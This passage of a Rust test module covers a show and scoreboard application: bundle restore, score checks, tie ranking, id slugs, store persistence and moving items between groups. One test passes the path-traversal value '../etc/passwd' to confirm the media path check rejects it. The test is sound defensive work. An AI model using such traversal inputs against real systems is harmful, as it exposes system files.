        let saved: Show = serde_json::from_str(&serde_json::to_string(&show).unwrap()).unwrap();
        assert!(saved.times_utc, "converted only once");
    }

    #[test]
    fn a_bundle_restores_the_chosen_parts() {
        let dir = std::env::temp_dir().join(format!("hrv-bundle-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let store = ShowStore::open(&dir).unwrap();
        let saved = store.bundle("test").unwrap();
        assert!(saved.media.contains_key("hrv-shield.svg"));
        let round: Bundle = serde_json::from_str(&serde_json::to_string(&saved).unwrap()).unwrap();
        // Change everything, then bring back only the playlist.
        store.update(|s| { s.items.clear(); s.events.clear(); s.boards[0].entries.clear(); Ok(()) }).unwrap();
        std::fs::remove_file(store.media_dir().join("hrv-shield.svg")).unwrap();
        store.restore(round.clone(), Parts { playlist: true, events: false, boards: false, settings: false }).unwrap();
        assert_eq!(store.read().items, saved.show.items, "playlist back");
        assert!(store.read().events.is_empty(), "events left as they were");
        assert!(store.read().boards[0].entries.is_empty(), "scores left as they were");
        assert!(store.media_dir().join("hrv-shield.svg").exists(), "SVGs back");
        store.restore(round, Parts::default()).unwrap();
        assert_eq!(*store.read(), saved.show);
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn scores_are_whole_points_up_to_9999() {
        assert_eq!(check_score(0.0).unwrap(), 0.0);
        assert_eq!(check_score(9999.0).unwrap(), 9999.0);
        for bad in [-1.0, 10000.0, 2.5, f64::NAN, f64::INFINITY] {
            assert!(check_score(bad).is_err(), "{bad} accepted");
        }
    }

    #[test]
    fn a_tie_for_first_ranks_everyone_first_in_sign_up_order() {
        let mut b = Board { id: "b".into(), title: "B".into(), ascending: false, unit: String::new(), entries: vec![], feed: None };
        for i in 0..40 {
            b.upsert(Entry { name: format!("TEAM {i:02}"), score: 0.0 });
        }
        let ranked = b.ranked();
        assert!(ranked.iter().all(|(rank, _)| *rank == 1));
        let names: Vec<&str> = ranked.iter().map(|(_, e)| e.name.as_str()).collect();
        assert_eq!(names[0], "TEAM 00");
        assert_eq!(names[39], "TEAM 39");
        // First points scored: that team leads alone, the rest share second.
        b.upsert(Entry { name: "TEAM 17".into(), score: 1.0 });
        let ranked = b.ranked();
        assert_eq!((ranked[0].0, ranked[0].1.name.as_str()), (1, "TEAM 17"));
        assert!(ranked[1..].iter().all(|(rank, _)| *rank == 2));
    }

    #[test]
    fn ranking_handles_ties_and_direction() {
        let mut b = Board { id: "b".into(), title: "B".into(), ascending: false, unit: String::new(), entries: vec![], feed: None };
        for (n, s) in [("A", 3.0), ("B", 5.0), ("C", 3.0), ("D", 1.0)] {
            b.upsert(Entry { name: n.into(), score: s });
        }
        let r: Vec<(usize, &str)> = b.ranked().iter().map(|(r, e)| (*r, e.name.as_str())).collect();
        assert_eq!(r, [(1, "B"), (2, "A"), (2, "C"), (4, "D")]);
        b.ascending = true;
        assert_eq!(b.ranked()[0].1.name, "D");
        b.upsert(Entry { name: "D".into(), score: 9.0 });
        assert_eq!(b.entries.len(), 4);
        assert_eq!(b.ranked()[0].1.name, "A");
    }

    #[test]
    fn ids_are_slugged_and_unique() {
        assert_eq!(slug("  Fox Hunt #2! "), "fox-hunt-2");
        let taken = ["fox-hunt", "fox-hunt-2"];
        assert_eq!(unique_id("Fox Hunt", taken.iter().copied()), "fox-hunt-3");
        assert_eq!(unique_id("", taken.iter().copied()), "item");
    }

    #[test]
    fn store_round_trips_and_rejects_failed_updates() {
        let dir = std::env::temp_dir().join(format!("hrv-show-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let store = ShowStore::open(&dir).unwrap();
        assert!(!store.read().items.is_empty(), "demo show seeded");
        assert!(store.media_dir().join("hrv-shield.svg").exists());
        // Every starter item must actually play.
        let cfg = crate::config::Config::default();
        let show = store.read().clone();
        let members = show.groups.iter().flat_map(|g| &g.items);
        for item in show.items.iter().chain(members) {
            if let Content::Group { .. } = item.content {
                assert!(item.content.playable(&show), "starter group slot {} has nothing to play", item.id);
            } else {
                item.content.build(&cfg, &store).unwrap_or_else(|e| panic!("starter item {} fails: {e:#}", item.id));
            }
        }
        let rev = store.revision();
        store.update(|s| { s.items.clear(); Ok(()) }).unwrap();
        assert!(store.revision() > rev);
        assert!(store.update(|s| -> Result<()> { s.events.clear(); bail!("nope") }).is_err());
        assert!(!store.read().events.is_empty(), "failed update left the show alone");
        drop(store);
        let reopened = ShowStore::open(&dir).unwrap();
        assert!(reopened.read().items.is_empty());
        assert!(reopened.media_path("../etc/passwd").is_err());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn an_item_moves_between_groups_whole() {
        let item = |id: &str| -> Item { serde_json::from_value(serde_json::json!({"id": id, "seconds": 7.0, "scale": 0.5, "content": {"kind": "text", "text": id}})).unwrap() };
        let group = |id: &str, items: &[&str]| Group { id: id.into(), name: id.into(), shuffle: false, items: items.iter().map(|i| item(i)).collect() };
        let mut show = Show { groups: vec![group("a", &["x", "y"]), group("b", &["p", "x"]), group("c", &[])], ..Default::default() };
        let ids = |s: &Show, g: usize| s.groups[g].items.iter().map(|i| i.id.clone()).collect::<Vec<_>>();
        assert_eq!(show.move_member("a", "y", "b", 1).unwrap(), "y");
        assert_eq!((ids(&show, 0), ids(&show, 1)), (vec!["x".to_string()], vec!["p".into(), "y".into(), "x".into()]));
        assert_eq!(show.groups[1].items[1], item("y"), "its time, size and all");
        // The other group has an "x" of its own: both stay.
        let id = show.move_member("a", "x", "b", 99).unwrap();
        assert_ne!(id, "x");
        assert_eq!(ids(&show, 1), ["p", "y", "x", &id]);
        assert_eq!(show.groups[1].items[3].content, item("x").content);
        show.move_member("b", "p", "c", 0).unwrap();
        assert_eq!(ids(&show, 2), ["p"]);
        let before = show.groups.clone();
        assert!(show.move_member("b", "nope", "c", 0).is_err() && show.move_member("b", "y", "nope", 0).is_err());
        assert_eq!(show.groups, before);
    }
}
